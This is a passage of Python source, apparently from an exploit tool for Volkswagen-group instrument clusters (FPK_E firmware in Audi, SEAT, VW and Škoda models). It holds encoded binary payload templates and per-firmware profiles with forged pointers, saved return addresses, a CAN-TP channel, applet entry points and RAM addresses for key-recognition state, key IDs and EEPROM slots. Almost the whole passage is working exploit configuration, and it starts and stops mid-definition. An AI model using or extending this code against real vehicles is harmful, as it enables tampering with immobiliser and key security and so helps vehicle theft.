FPKE_4320_TEMPLATE = zlib.decompress(base64.b85decode("".join(FPKE_4320_TEMPLATE_B85.split())))

FPKE_4193_TEMPLATE_SHA256 = "f4ab615147c89c14eb3959253cdc132b95e4c1c9dfa7c56b239a7a5411e7c4b0"
FPKE_4193_TEMPLATE_B85 = (
    "c-rlmQE*&S9LCSh-t2BRY3`<}2%0A7+KQ4?f}*rGMNyTK5HuQ66h%}JRI-DIKJ=keM$4Gt!9$rocreC;868t;P^^"
    "vz58A{`r^AeyhA}3l?LE%9_ip-~FIm}iDl+7MXLG;3zjOZgoO{l>-"
    "`*P`W@090;{O{3VqWZUq)@4<=;4U4EbpjgWg>cS2c@##gT0llt?PL8{F1Uj{fVkiU2E$bdT)Pr&=o^cYB)QkK5Ac"
    "E=$EO{EC@U0C;hEZw@8R3ie+Iq<sWMb`}NustFMoHETULQ?N<e?8*)Zdeye_LIj~K$t-"
    "wkZ(|z9F^6qPz?aH!VAsoeGP;Y?hMWEgxs;8PE;!eYM%|!n}H}q*pI3gU4sgBQrcFyfL+vz~x7x(MFSLw#5b>DSQ"
    "<K=$N7R79pvs{FVW~rRTa9z6k&FfO4_QfHeZBZ;f-_vtKij~4R?Cdwkp-"
    "i7|wtv1o`g|{j)VPJL5_P^J&B}Z>q**GY%G*}4V&yQajzLZxb3j+_HQ8yP8;MnbZYFj*=ncdwL2o8@2IzN)oe6q3"
    "v9mz`Kx{7P5n@$%9R^G`4|F}TYS1f*)qq}4>}=346FUd=+r-"
    "WV{V}ompuZ=U0R20$^FYTxH(3(&LShR*uON0l=yk+uL8pmb0Qya03qgNG>_X7r5xWTVFtIw&C104V9{Wmc5$NT_E"
    "(YB}tO4{UVvV485W58Q2gEJ~ogsD^=wFB}1|9v<WS8T-"
    "B6bDnWyG!oy@uEl&^^Si0{tqnt3kg{Y$@n{#Fl~niP$xu?R_Ro;Tk5^g#9759CRD8Ye9DtyAJeLV%LM-MQjD=0b)"
    "0RK1A$B{PLB_Zo>N|v6VP?h}{gjh1e?4UBqqyy@gma=$*t?gWf~zR?tJlZbSbg)`H&jwaHp>of5kp+f3{Z^gm*4="
    "zqlSME@gp7y2KuyV3uMtwH}I){g%7jmhr8dm^#5I6sJWp#KrO7yXaeedvG0I??}#twaAKc0c+bu?NuqGA4Tv{fF3"
    "kT#LjW!gdjR82yjfBj|s`HlY6zdldbT*kkB_#2!cg`_^P#=zqkX!22GtjW`F0J&FEDtQ-B0*i-"
    "0##GXd~BlZmXAF&?vzx^hA7X6RdbLcU|p2zh@Y!jZF*bC@?#Cp;Hh)MK6VpAERkbp<d0{w()c@J+V86(m?Dv$5&n"
    "@pXw<Lz8)Z0r8M;?O5DpZvRxI@PZF?VtA6R5tyvPUEUSvhTPvazwgEa_1d3&$-"
    "&GnGTG}Ju!~*=%93^bR#2!QVwFBocG#%qolH|dZIF|dFHC6?|*b1lit+r=<}YJPqbP((cm#XXR_v2@k%h6-"
    "tsPMM7%!i|I)Khaz0sVOvd@WQuE<BzaxY3<s+_e2c?*%5&QYQf>WP0bD-"
    ">{NKZO4AlifM?fVmE5h=%9CSgrkw@Xh=n&`9{M>%0kI^`63f;E-n{*OmI;lGFD<Jot2@YLY-dUHjU|FTkKWVM@iw"
    "=Ed?Q*O+W91Ok2KSMhE{#9K=%e#)&=qAP}K_#+BM+d?vA;v9d(cocur5cTl4Ps0NYn&qjvRg)5`CLr%n>o!Eyb;e"
    "GJMtUiu3&Mb{ri92*oD*EYt9MJe_Z!pTx9>5ux2)ID_1kB)7y8d%@#%8W{E}KQG4_~qdh@{gU@&<?0-"
    "hTSLg_<V?mfWcO(;ua5Aa>CKKUA(oQ6%$3#;1-I#wnu=Ia~oS5S{)?}@yY3*R%OE~lE)IMkZ1r1SjYX"
)
FPKE_4193_TEMPLATE = zlib.decompress(base64.b85decode("".join(FPKE_4193_TEMPLATE_B85.split())))

FPKE_5400_TEMPLATE_SHA256 = "fbcab33aeee54ffe8aeb55040766cf9d5ee4a97ff70b8108f949b56d79fadac3"
FPKE_5400_TEMPLATE_B85 = (
    "c-"
    "rlmTTEO<9LDFc*KUzrF4C%{AhJ^N0u|J%RqM8D)mlM8Q9)6vR;`M)Dk|Mw+p2hZFqO1uO!UDAH9qvAF+P~s7!&)@"
    "2V#8ip%qL_Q<Eko#u!Z7GtQg~eDkp@P%9zIf5V>d%<s(q%*>fH-"
    "=2dI^D!Uu@&Aniu{3r#5>l!ndN?91%PF<2p@`lFy`%hnZ)^FrbshcZ6a>A>3d@)f#Y!y<2oY7=uB|`Wi5f?j1yVw"
    "ks<OI}%lZ`a^956G@)nN`YF6#GB9zjt72>y$yWOjpUoothI+a)*cIyo(*3gh}SS024W4*_Y!ug_#>AwHmdT6I+(e"
    "wl>QcP75yIViqrCE*7(n7=)i^KU=rOopdLCy}!sRu9-"
    "Z``d}uVR630xDNH8Y>av3{_U&*7m+;1G?Ubl)7F?%B}B@*`BmHW(%O52dJG<==+hh+4lsDXE0-"
    "qXCYjNs*HIZN^~De+&-"
    "*SEVwP8$^urQ0x`{sUDmEyDxl^<&|0Wi8O*#bnTfXOI1}_c#L7W`PHYkA{lpf7{)O0CxRW*6*`SvYI|uX%VoN}`5"
    "~~2+Lu@JNw~1AP{)AW+=x>Rg3wnfDHRuz>&cpG0#bh<0n}{VrHxoM_^d@4pp!<m}1N||v3qbE9RtNeZu?s<u5xWR"
    "<**24147!2XC7{<4s|UT2SOe%C#Fm5ph}fl|zarKM`bT0-pnoTJ8R*1zlU<HuMC=OCYl*D@y@A-"
    "3c>58%3iJoWt_J-jv6Y~IAa)JtQDWDEF5F?V>u^32TLpRzvFky15leyYBeoj!Ah9)|_Y%7S^boNdK_4Y{6X@uxCR"
    ">a5KCzo|9EjZlx`WuQpnHj}13f_OHqd*Btp|O8*zKT?5Nie<e9dGnxXu#01LqvEJ3+S-"
    "YeoMf)`tE^>@M^_Vt1qe5o<^PBX$q&yl%34(bI_Chxa$J4(uzjPV_%w_oM$2djS29SQq*qu?Nxrh&_b<N30wDuis"
    "=Fa4jYFFwQGtkD&h%dldbT*hcg}VvnK!5qli{kJuCFf5bMS|Gi<dC(*ZvJ%#r$v8S;=#Cp*Gh&_Y;M{G0tAF*fA|"
    "A=it|0DJs`rn%-"
    "dmjCd*bBH`66?jeL+nNLKVmPT{}Fo`{f}55`X8~a=zql0=znjSOrrl0vvS3(KEDP6epCF%(gMqop;OH`Chg<$<ae"
    "2w)XB!3jXk;VfxoXf^0k~!{(VNBN?Sb>WS#5irytd6Z1p8GC*xzsq<t)Z-"
    "cj?MEl$m>w;0+J*H<1NmbR33WNcW<VXTvP4W4ckE-tQ|>X^1^=BlIpKYC6`XG(Wvoafq!R?B$QdkoK;thr6R>rJE"
    "&oneiL_eR}cfWcFoPnNnSIey1feUan$rFVU~#1{6j6mv9UzkXJ5`m+ulD&8LH%|`Z%PA_}s_et{*DJKn+n7zfP=y"
    "W8h7STC#9p#iU<COO7wA`A_>;A7tBI&*-otPx<%HzLZgkRWBulvg@+?SYQNLJced*`yTKjr2;$-"
    "(HW+%shTcZ@TN=3;n*oIeJqm#xQ}ELnFwte-rQ(rI&yob}kY^G-"
    "Tz{F7S?*y0g>>G;Glju1JIvuHBn@k%ur85_l<3|5X30og61t$Z$~|Dii!Hdc=LkN%XZyQy1!m#Xh>r589KODtD=m"
    "fH8<MFyvcu=ke>h26jL{c;^)Rpy0>^G9tmS*t>QC&S6wU@|#3CXxt+V(wCC>HmPlWAS)=#?L~Fb{(9yXAUHW|FOU"
    "R1p~2A5&"
)
FPKE_5400_TEMPLATE = zlib.decompress(base64.b85decode("".join(FPKE_5400_TEMPLATE_B85.split())))

FPKE_1651_TEMPLATE_SHA256 = "42cf0142deb9e32eb61a2b7b169f41148fd630b149028635dc6c67c6272db046"
FPKE_1651_TEMPLATE_B85 = (
    "c-rllTWl0n0EW-(Y<IWY%Wf|gsF#9tS*&Q$wptYh3Mgtts;#0{MW_mjS``%$%ZBivi4P`T3Wh{tcu-"
    ";p8d@uIllagWV@UL&3DxaGqdaJ62r+94GoCYNw*BYd7Fq&ov}bo_{xjd4>zq0N%n@QDOoWN>e-4ImEU1oo#;-"
    "xcmp*sIIp-"
    "7JxO+6xX;m7vxu<M(eZJhHMOEz~dF<Wuv*kZ*iXvfV=M@Se|DqyG2*py8rSmcCbPf$JEAEi2%I`3Lovz1;EPb3US"
    "vp~sWTreW2<UY6DxELtuz+MLhb1ms)iGRNP%@dFXm9-FeZ@AXS(|K=WI0k+HZ^^q*mlMGY&-"
    "RRxrj;@g*NQ#@V21<>e54X$yNOl(fx8#GE??TL<B-%*(rHYmuRQAE&<iyc~$MI?Xx5+s?+6V%XHb$zQvv1_C-"
    "`)g}S^J$^4s4+5e`IE7OG)E6^;VSe+^B?l*D@b^07r=ebR?s9$Seoj#`TQCFw;9u>iu`Vs1)LNVw8Vi$qV{ld#iK"
    "+hyL3G_l@lR+;hHU;zsVx^$B5W5)k9%7e(K0@qL(7zG840Nc=%gR8P6PpTp9<gbln~7ZxdL6Oppx-"
    "4{4th7S80hba%>aFjSRAzfOD~&=Z6$UE=sCnHKrbV9CFr%pW`Ta2*j1oEC3ZFFZeo?7`-"
    "#oQ$X+kI2FDe#YeCl%s{-"
    "9ftQvGHu^P~C5xWlb$HcA&{SC2N(0#;i0DX$sjra_I<z+Wvdx*^ey_DF^pw|$)1@s%l=7QcqY#!)C#O8zUB~}MIM"
    "Qj1im;1bIA&wnli$K>CyA|{*Vz+_bOl&de?Zj>ey^q)(pnHhj3Hl_ldeG7RUUnBgr^J?Eor&EIx`o(M&<SD<ptlj"
    "b2Xq&)d(r=hHKP9!YeN4!;AQvWoJj0`93RA%q5lzk0R4~HgXn+69zy>k){Oo~>|yjjVvnHz9rUtC(SL|7$7hk)V^"
    "}X@E71RltwjGL)`I>=>~ZuzVo#v|5qlE-"
    "?~s?RLjNPS8s|M?PvICK_B8q*u{G#_#GXO_Blax%AF=1q|A@6><ZCZ`9{rEl3+OS#Uc~2(*jg-"
    "`*h}bt#9l`KBlZgVAF*}lf5cuz|0A{@{qL}sy@virYy-"
    "}1#9qhyOsoz4kC=`AN9^2!X$tsw^cjYVWS!4%*+j%SSVm^qXHM96&>nYTePxz>M^89&dOG_7m5n8L_QunZ)N$K7K"
    "6<_b-ZC59lzL!T!~Ja!CT+{Mtzar?+eu6_>YO;%kUP1c>}=OGjWMqZivQ7i%65j>@{L352)fpGB&1dTsF^Ko67RS"
    "}<wK`igJSD|ek1dr>pF+LCnLO9Ozj-ueb2qWe8v)1(iRsegu}aXE<m<FZT_rmT_V`s-M?FZY0o_|-"
    "Ft;?XEak7f7|j?{`ttH>R+^;W}h{TJ4;JU1QB)DorZ6^I}^BTY~cR$)ku#{%5xU^>UaHMmsts`Kc4#2UPG6H0Z!G"
    "6REhLj-&lk13~bBTvS@X0azf8Tm6-#et<BpP&OB(1I4(}>$<A<|;q-"
    "C%oB_%JZVXwok&)h@e7FQptlD#JRc2|KrH_7|r|?W_OgtGQchG<RS0tZ+m2w}E`;}5>J3m8eL&nr9ntzlKaJP|AK"
    "yO3w5)}gSoEyA&q!5e6;_<lJ#{zK~`=>^N$TGruZVC^bjf5kSh>`io46g0Xm`es?$#MJ6v;#GZ_6K+F49PoDTb(W"
    "6x(CLUe)t7w__H8z;rnVR(3Eb<-il<YFos-;#X>U#YfIqthA?&J@70$4(!8U-"
    "rzTZ1xW9kO`qI6hA5Ct3bH&lVkG`#r`^APCei7PTB32i!cfP+e-"
    "U)p^(M`W}_<bY4Lpwk99GFgnLb;`S%hy|8e*Ry#y^6R"
)
FPKE_1651_TEMPLATE = zlib.decompress(base64.b85decode("".join(FPKE_1651_TEMPLATE_B85.split())))

FPKE_0640_TEMPLATE_SHA256 = "713f871c28c6b2e9e68c4ea532d4bcf2ca41b54c972786280bcea912120120d4"
FPKE_0640_TEMPLATE_B85 = (
    "c-rlmTWl0n0EW-"
    "(%wD?P8{37_dT9~LBBCOtidt<cMNx~i+A1n4B5Kj9RS|2&vKk&V@qwtZkeEn}4@wLv#u#IY6hy7q2NHcCf|Qsh@}"
    "Qw1jj0i4JagIhpMSfdZK#;EXL5G_neSZZ%$$GbtPoRSDolmR92DiG-`t0l-"
    "~EaweeSSz&LiB%&R$99HS;)!hMCqUV=P|U9+3OQzT>*~x+>yARYGx@R-"
    "QZUwaZ*6neLRKR@o&ilbOwYHIfNW%wk%VoxZ*PllM&4Xfh`RC6mR8I<K8?tI0|=i+Lo=H5*z`+HU6GDcOuFJ6}|`"
    "CC6-"
    "M)NW^|Wa<G`M1{{EluU!R9HF)Zp$`LAAL^G*clw~3^@Z*FVqM4eJg2^#xV?|%+4U`uOq2EH3DqBt+x4XLt+4Wi%?"
    "eUxK0ow*eV4oM5g5Z1FsqNC-zOFW{Uxz!pnoP72i;FB4|Hh1n<YTcBQ_m$HL)3>*AmMIy_wid(A$X>fc~6VA?U-"
    "zE&}}rv5P?m4!GGRpyv>~6m%uABG7Ay6@zXeHVgE-"
    "#4ZEfL2NeY9%6GqpCncSTKmS$=3<+PB|(=Hn+JL|vCBbkBsL%PHey$R{*>4P(A~tY1l>pMDm*yoW>@3=L2M!DCB&"
    "`)T~BNg=w@Q2px+|481%=)%CHN>t_6L9*ma=K5L<%J;<s*gJ+_P34WMg@-"
    "3YpgSUKo7h}{JGBVsp$?jlwJ`WUfF(1XO5;=K2rn^oaGKx`T48e-L;8;LCky_MK4pm!3x6?7-"
    "D6`+q0yAAXJvD?vOzIU@b@OdLvgLM;I33@%TJJJ7$twR4JR*U{etPcH;*j?y<#O_A_>vpqxoZE;s;5ZYz2mO!Oz3"
    "6|$R-^wByAS=3*!}2##2!HZBen+p?*}(~5PgK$L-<S)dl<_nwif-"
    "5*dyqF#MYtz5qlK<kJx(jKVpxe{~dC($I<_YJ%RHVu|^zAVjIx^h&_q^N9-"
    "x|KVnVjf5e_f|0DJc9{lKL&!YbkYeugi_8dMp#Gc18h`oURM{FbdAF&tF|A=iu|0DJi`X8|t^uHcAdl~(YSS!v^#"
    "9qPiBDNX*kJzi|f5h6*|A-mrf5gTYR8_!-qeoH91Mj$sI<e0fecB>jzDuX9Ia^In-ez`P{uo=%Mh8zB`l-"
    "zF`rUQZIXUbB*N3l%@lUUz8;0&5ED}a9<{9%f3(cHXbgncFqbzGa9skvQ#;}Hb?Utc$db^cIG+?Vp*1~EV#5>N=e"
    "PCTazu3`lzaeSkU2~AvegvN{{$hmpFJ~P2j4t$ELrhQz26yL9K(W7W-BZ+(@^^Rlb=Y6N6{lyrQy4}@H-"
    "}eSCOkyWM<J#EqqQyLoMFsG>i<p4l?!scV%}nFJu1D9mR|c3&N^2tKWr_!)$IPsDAH4UUvltoqbYlN#rEP)>U_0t"
    "`zX>B!)t~Pbyv8)%ALV%YZJUSrU`w-"
    "F+OV#i{kv^mL4!vBc;Tl#T2fi#jdoanYCrsp8Y)ERM}cHS=YWN!KR5k5tLszn#i#>MQX)zZY@jjIdLT9v*Xb53^V"
    "xTIVZR=hmvG6SyGZL@g=pA3ozVXYXM(4zveo5FdB_2nU6sJ+s88IfTl&gW1jnGeO<PEuYcFBfSgr3{Q;qh{xRjxg"
    "{G&2Z{nYdp^$!EPrt;=s}=Q{VHBk#M70`#^%ihjMW}Y+zieB%DzT>gwcq+S?cdv1&|3J_XGeQ?yt(e^i4PBjlA5T"
    "UtBHZ0gxC;owZ2J4elP2$%?^KV;rCc;Gw*xV>QEq5Xvc^h!;whD{3Ap0sG8U3Hv&dZFgFx7+dcH(M?lE5ii{o^RT"
    "(uIy)yb_^jm)+lm&9^zY+quPWfS{j;M9s{?E+4Zt2aqQHL*kN>=6*l}dWA4l^a|^qrlEgL^`jM|LFk>Hh-R7>!K"
)
FPKE_0640_TEMPLATE = zlib.decompress(base64.b85decode("".join(FPKE_0640_TEMPLATE_B85.split())))

FPKE_0510_TEMPLATE_SHA256 = "1238d9d1a14a301fc5fb63e71e45540780e2a5d16bccd81cafd05aa062cd7591"
FPKE_0510_TEMPLATE_B85 = (
    "c-"
    "rlmUu@M>0LD*md;je2{uy_JjfrlE<0_(}V~U7w3{X^%p_`&kMMMRiIu#KSw~OIH6CM^d0*Q&n_<)2EFvb`IqGk^Z"
    "n~H);1l?km$b*K35HlmRp7!)^U%$H>wuOnwcAC?E?eF|+PkX-hREV)K7RJJ84w`m6Xm6w1??KI%K6cPK<`dq1cdM"
    "oI+Iiev%T61RF)vZRB_y{k2Yxk;S9OsPx)w>uwDQ<VzbbR5WTsn&Uad-"
    ")Co|jm+9VUcJck+8D*cw)58t*~x6RxTmP{5Wmikpb(JooJ;V_?MxpqS*mT$51Pm*jxwaOQlZOO6Q8CUI`C7J$}F5"
    ")5(3`=G}TWZ_AZ3)9UG`8F4P&;?Ldk(r?UsTn%S+ab$zMO>G=H;vUwo7Kn`tpSyj3!h)>3pqDzNlS6%FY*rbMI>R"
    "o_h@X@H8;z96=X#cv&9knZ(9{t|68H-"
    "9RiK^lQWlKz~4NJm@coO#pq2SRv?MVntZ@*IqUe^bBIfpcfIl0Q4$ilR$4Gb|L8Zh+PDFFR>EPM~IbzK1FOY_VYJ"
    "hb}{Jb#HN5=NbC~OD~XkXP7#|5`W<3P(4P{!6!c+Ymx1mfHVt&-"
    "TQ9pD%O^G+^n7AhfL>1QO3)jKT?Kk8u^FI0CU!OGgT$@@{Rgpf(4m7~HWT}jSOw@RV%LJMCw3j^b;M?Yev8=kpm!"
    "6S4Z4Ha4WN$`n*-"
    "YT&dYAZ=Z4r#SO&35(94KbfnGywF6b6w)u4A0n+Lj$*nH64#1`Pr_g;20j#0#J!Tut)5OgiETR}GxyAAYaVz-"
    "0dPHYkAR$_}mcM-b-{g2oZ^n*iQR)fz5v89-f*q!Kq#O^}>BUX$4N30J0kJ#Plf5h%V|0A{x{qL}s-"
    "HYQ8vHP%3h~1C=N30(GkJtm~f5aX{|0DJg`X907=zqi>M*sW4%U0l+PwWxA|B0<cP3%$hKVpxe{}Fo}{g2ox^gm*"
    "&(f^1&f&TZSmpzI8N2~$I8e&i3btm>T`X8}p(Eo@vqW=+l7X6RdbLfA>o=5-"
    "t$;;ND{}Fou$8}<B@g67kBKjY(b?AS@UPAvPwjTYD*vsgD#5SP+9r3bP(Eo@vq5l!Ha6BP4yrAm>J{*0TX7BiiRa"
    "Do0Yw&4HO!+RIa-J7G{ovTyO}Vm~&%}FASmue$@_M{=EOm1zvoZUxhxJdVWm=XQ>@5*iC*~RQHH#FDD>+-"
    "5x<QsTjrRX)JZ(8$zP!2bn_jijiiebnWi70xPQ2-M-"
    "Mh}^3yN($>J7;l?wo_X_5=8Q=_docf4Tk0M@(UMT4IDkIJ_%&1d9D-)1H!bsbE`M_ipv&TX}MdH-"
    "%+ooM!)Q%ZP{AxhSOke>Ascoiz-(Nb|pGxprQzSDwFA&84~XXz95x;m&jA6-"
    "J#&w?(@SStVx5>`wOnZ8c;suT)L`q|R0QwhkgqDZFNwP<N&0tK99(rY6C2V}>vX?Bg@4TQql#OS;2Q4U`hQ7E^fk"
    "W_r?=XV#Wkd-mgeQ)O$-"
    "Xr22W1&bl_MOc2}7$V16G^sVmxs5C#;KqSaK*hfO33dp`V{Y(b4rR$?vaBpw7DyUp=b^j(&IG=2*Y-"
    "SlI3AB{nU6r>8^<!nfY#ZaLmvAle_pX*UvS5ckQ`O_217y@JwwW$3r$alz{o!peIfn2o_>j!S1azf!yrm25cBmA%"
    "(sBsYC>0q|J<^8NkRRbjlXrT{c>OT#P!9WeRQ;Q+v_WicD;Wfk~BokR70HVC=ja?>z!|sf#1v8Xi?$MW`2)#7W=-"
    "}of8U0idBrM7>&hZ_KytBryKr2&<a^O;oL~nZg=0mkC2dQH5q*}>M|NK`eh8r7<7IiRD^QWuY^#pTYl87Bkmkm|I"
    "EDemi~+zwg0lGWMu(SrKPueKhv@f-`R<1-4k&<a(BUg^It7(lj8"
)
FPKE_0510_TEMPLATE = zlib.decompress(base64.b85decode("".join(FPKE_0510_TEMPLATE_B85.split())))

FPKE_PROFILES: dict[str, dict[str, Any]] = {
    "83a": {
        "name": "83a",
        "target_label": "Audi FPK_E SW 83A (83A920700E)",
        "block_buffer": FPKE_BLOCK_BUFFER,
        "cantp_channel": 9,
        "cantp_ptr": FPKE_CANTP_CH9_PTR,
        "pointer_frame": FPKE_POINTER_FRAME,
        "pointer_offset": 0,
        "level_address": FPKE_LEVEL_ADDRESS,
        "forged_ptr": FPKE_FORGED_PTR,
        "template": FPKE_TEMPLATE,
        "template_sha256": FPKE_TEMPLATE_SHA256,
        "applet_entry": FPKE_APPLET_ENTRY,
        "source_param": FPKE_SOURCE_PARAM,
        "result_addr": FPKE_RESULT_ADDR,
        "marker_addr": FPKE_MARKER_ADDR,
        "saved_mpua3_addr": FPKE_SAVED_MPUA3_ADDR,
        "saved_return": FPKE_SAVED_RETURN,
        "caller_return": FPKE_CALLER_RETURN,
        "caller_r29": FPKE_CALLER_R29,
        "ram_s0_addr": FPKE_83A_RAM_S0_ADDR,
        "ram_slots_flag_addr": FPKE_83A_RAM_SLOTS_FLAG_ADDR,
        "ram_recog_state_addr": FPKE_83A_RAM_RECOG_STATE_ADDR,
        "ram_last_key_id_addr": FPKE_83A_RAM_LAST_KEY_ID_ADDR,
        "ram_eel67_addr": FPKE_83A_RAM_EEL67_ADDR,
        "ram_eel68_addr": FPKE_83A_RAM_EEL68_ADDR,
        "ram_eel69_addr": FPKE_83A_RAM_EEL69_ADDR,
    },
    "5400": {
        "name": "5400",
        "target_label": "Audi FPK_E SW 5400 (83A920700D)",
        "block_buffer": 0xFEDE78F4,
        "cantp_channel": 9,
        "cantp_ptr": 0xFEDE98B4,
        "pointer_frame": 1016,
        "pointer_offset": 0,
        "level_address": 0xFEDF31BB,
        "forged_ptr": 0xFEDF31B5,
        "template": FPKE_5400_TEMPLATE,
        "template_sha256": FPKE_5400_TEMPLATE_SHA256,
        "applet_entry": 0xFEDF1900,
        "source_param": 0xFEDF1A00,
        "result_addr": 0xFEDF1B00,
        "marker_addr": 0xFEDF1C00,
        "saved_mpua3_addr": 0xFEDF1C10,
        "saved_return": 0xFEDC3B78,
        "caller_return": 0x0009DC9A,
        "caller_r29": 0xFEDF3270,
        "ram_s0_addr": 0xFEDF2DEC,
        "ram_slots_flag_addr": 0xFEDF2E21,
        "ram_recog_state_addr": 0xFEDF2DD6,
        "ram_last_key_id_addr": 0xFEDF2D58,
        "ram_eel67_addr": 0xFEDF2A90,
        "ram_eel68_addr": 0xFEDF2784,
        "ram_eel69_addr": 0xFEDF1ED4,
    },
    "5320": {
        "name": "5320",
        "target_label": "Audi FPK_E SW 5320 (83A920700D)",
        "block_buffer": 0xFEDE78F4,
        "cantp_channel": 9,
        "cantp_ptr": 0xFEDE98B4,
        "pointer_frame": 1016,
        "pointer_offset": 0,
        "level_address": 0xFEDF31BB,
        "forged_ptr": 0xFEDF31B5,
        "template": FPKE_5400_TEMPLATE,
        "template_sha256": FPKE_5400_TEMPLATE_SHA256,
        "applet_entry": 0xFEDF1900,
        "source_param": 0xFEDF1A00,
        "result_addr": 0xFEDF1B00,
        "marker_addr": 0xFEDF1C00,
        "saved_mpua3_addr": 0xFEDF1C10,
        "saved_return": 0xFEDC3B78,
        "caller_return": 0x0009DC9E,
        "caller_r29": 0xFEDF3270,
        "ram_s0_addr": 0xFEDF2DEC,
        "ram_slots_flag_addr": 0xFEDF2E21,
        "ram_recog_state_addr": 0xFEDF2DD6,
        "ram_last_key_id_addr": 0xFEDF2D58,
        "ram_eel67_addr": 0xFEDF2A90,
        "ram_eel68_addr": 0xFEDF2784,
        "ram_eel69_addr": 0xFEDF1ED4,
    },
    "4193": {
        "name": "4193",
        "target_label": "SEAT/VW FPK_E SW 4193 (6F0920790A)",
        "block_buffer": 0xFEDEC0A0,
        "cantp_channel": 9,
        "cantp_ptr": 0xFEDEE034,
        "pointer_frame": 1010,
        "pointer_offset": 4,
        "level_address": 0xFEDFCBEF,
        "forged_ptr": 0xFEDFCBE9,
        "template": FPKE_4193_TEMPLATE,
        "template_sha256": FPKE_4193_TEMPLATE_SHA256,
        "applet_entry": 0xFEDFB900,
        "source_param": 0xFEDFBA00,
        "result_addr": 0xFEDFBB00,
        "marker_addr": 0xFEDFBC00,
        "saved_mpua3_addr": 0xFEDFBC10,
        "saved_return": 0xFEDC90A4,
        "caller_return": 0x0009C970,
        "caller_r29": 0xFEDFCC8C,
        "ram_s0_addr": 0xFEDF6C6E,
        "ram_slots_flag_addr": 0xFEDF6C68,
        "ram_recog_state_addr": 0xFEDF6D1F,
        "ram_last_key_id_addr": 0xFEDF741B,
        "ram_eel67_addr": 0xFEDFCB04,
        "ram_eel68_addr": 0xFEDFC7F8,
        "ram_eel69_addr": 0xFEDFBF58,
    },
    "4192": {
        "name": "4192",
        "target_label": "Audi FPK_E SW 4192 (83A920800B)",
        "block_buffer": 0xFEDEC0A4,
        "cantp_channel": 9,
        "cantp_ptr": 0xFEDEE038,
        "pointer_frame": 1010,
        "pointer_offset": 4,
        "level_address": 0xFEDF62EB,
        "forged_ptr": 0xFEDF62E5,
        "template": FPKE_4320_TEMPLATE,
        "template_sha256": FPKE_4320_TEMPLATE_SHA256,
        "applet_entry": 0xFEDF4A00,
        "source_param": 0xFEDF4B00,
        "result_addr": 0xFEDF4C00,
        "marker_addr": 0xFEDF4D00,
        "saved_mpua3_addr": 0xFEDF4D10,
        "saved_return": 0xFEDC3B78,
        "caller_return": 0x0009CB62,
        "caller_r29": 0xFEDF6398,
        "ram_s0_addr": 0xFEDF5F1C,
        "ram_slots_flag_addr": 0xFEDF5F51,
        "ram_recog_state_addr": 0xFEDF5F06,
        "ram_last_key_id_addr": 0xFEDF5E88,
        "ram_eel67_addr": 0xFEDF5BC0,
        "ram_eel68_addr": 0xFEDF58B4,
        "ram_eel69_addr": 0xFEDF5014,
    },
    "4320": {
        "name": "4320",
        "target_label": "Audi FPK_E SW 4320 (83A920700B / 83A920800B)",
        "block_buffer": 0xFEDEC0A4,
        "cantp_channel": 9,
        "cantp_ptr": 0xFEDEE038,
        "pointer_frame": 1010,
        "pointer_offset": 4,
        "level_address": 0xFEDF62EB,
        "forged_ptr": 0xFEDF62E5,
        "template": FPKE_4320_TEMPLATE,
        "template_sha256": FPKE_4320_TEMPLATE_SHA256,
        "applet_entry": 0xFEDF4A00,
        "source_param": 0xFEDF4B00,
        "result_addr": 0xFEDF4C00,
        "marker_addr": 0xFEDF4D00,
        "saved_mpua3_addr": 0xFEDF4D10,
        "saved_return": 0xFEDC3378,
        "caller_return": 0x0009CB5E,
        "caller_r29": 0xFEDF6398,
        "ram_s0_addr": 0xFEDF5F1C,
        "ram_slots_flag_addr": 0xFEDF5F51,
        "ram_recog_state_addr": 0xFEDF5F06,
        "ram_last_key_id_addr": 0xFEDF5E88,
        "ram_eel67_addr": 0xFEDF5BC0,
        "ram_eel68_addr": 0xFEDF58B4,
        "ram_eel69_addr": 0xFEDF5014,
    },
    "1703": {
        "name": "1703",
        "target_label": "VW/Škoda FPK_E SW 1703 (5E0920790A)",
        "block_buffer": FPKE_1703_BLOCK_BUFFER,
        "cantp_channel": 3,
        "cantp_ptr": FPKE_1703_CANTP_PTR,
        "pointer_frame": FPKE_1703_POINTER_FRAME,
        "pointer_offset": 0,
        "level_address": FPKE_1703_LEVEL_ADDRESS,
        "forged_ptr": FPKE_1703_FORGED_PTR,
        "template": FPKE_1703_TEMPLATE,
        "template_sha256": FPKE_1703_TEMPLATE_SHA256,
        "applet_entry": FPKE_1703_APPLET_ENTRY,
        "source_param": FPKE_1703_SOURCE_PARAM,
        "result_addr": FPKE_1703_RESULT_ADDR,
        "marker_addr": FPKE_1703_MARKER_ADDR,
        "saved_mpua3_addr": FPKE_1703_SAVED_MPUA3_ADDR,
        "saved_return": FPKE_1703_SAVED_RETURN,
        "caller_return": FPKE_1703_CALLER_RETURN,
        "caller_r29": FPKE_1703_CALLER_R29,
        "ram_s0_addr": FPKE_1703_RAM_S0_ADDR,
        "ram_slots_flag_addr": FPKE_1703_RAM_SLOTS_FLAG_ADDR,
        "ram_recog_state_addr": FPKE_1703_RAM_RECOG_STATE_ADDR,
        "ram_last_key_id_addr": FPKE_1703_RAM_LAST_KEY_ID_ADDR,
        "ram_eel67_addr": FPKE_1703_RAM_EEL67_ADDR,
        "ram_eel68_addr": FPKE_1703_RAM_EEL68_ADDR,
        "ram_eel69_addr": FPKE_1703_RAM_EEL69_ADDR,
    },
    "1701": {
        "name": "1701",
        "target_label": "SEAT/VW FPK_E SW 1701 (5F0920790A / 2G0920790A)",
        "block_buffer": FPKE_1703_BLOCK_BUFFER,
        "cantp_channel": 3,
        "cantp_ptr": FPKE_1703_CANTP_PTR,
        "pointer_frame": FPKE_1703_POINTER_FRAME,
        "pointer_offset": 0,
        "level_address": FPKE_1703_LEVEL_ADDRESS,
        "forged_ptr": FPKE_1703_FORGED_PTR,
        "template": FPKE_1701_TEMPLATE,
        "template_sha256": FPKE_1701_TEMPLATE_SHA256,
        "applet_entry": FPKE_1703_APPLET_ENTRY,
        "source_param": FPKE_1703_SOURCE_PARAM,
        "result_addr": FPKE_1703_RESULT_ADDR,
        "marker_addr": FPKE_1703_MARKER_ADDR,
        "saved_mpua3_addr": FPKE_1703_SAVED_MPUA3_ADDR,
        "saved_return": FPKE_1703_SAVED_RETURN,
        "caller_return": FPKE_1703_CALLER_RETURN,
        "caller_r29": FPKE_1703_CALLER_R29,
        "ram_s0_addr": FPKE_1703_RAM_S0_ADDR,
        "ram_slots_flag_addr": FPKE_1703_RAM_SLOTS_FLAG_ADDR,
        "ram_recog_state_addr": FPKE_1703_RAM_RECOG_STATE_ADDR,
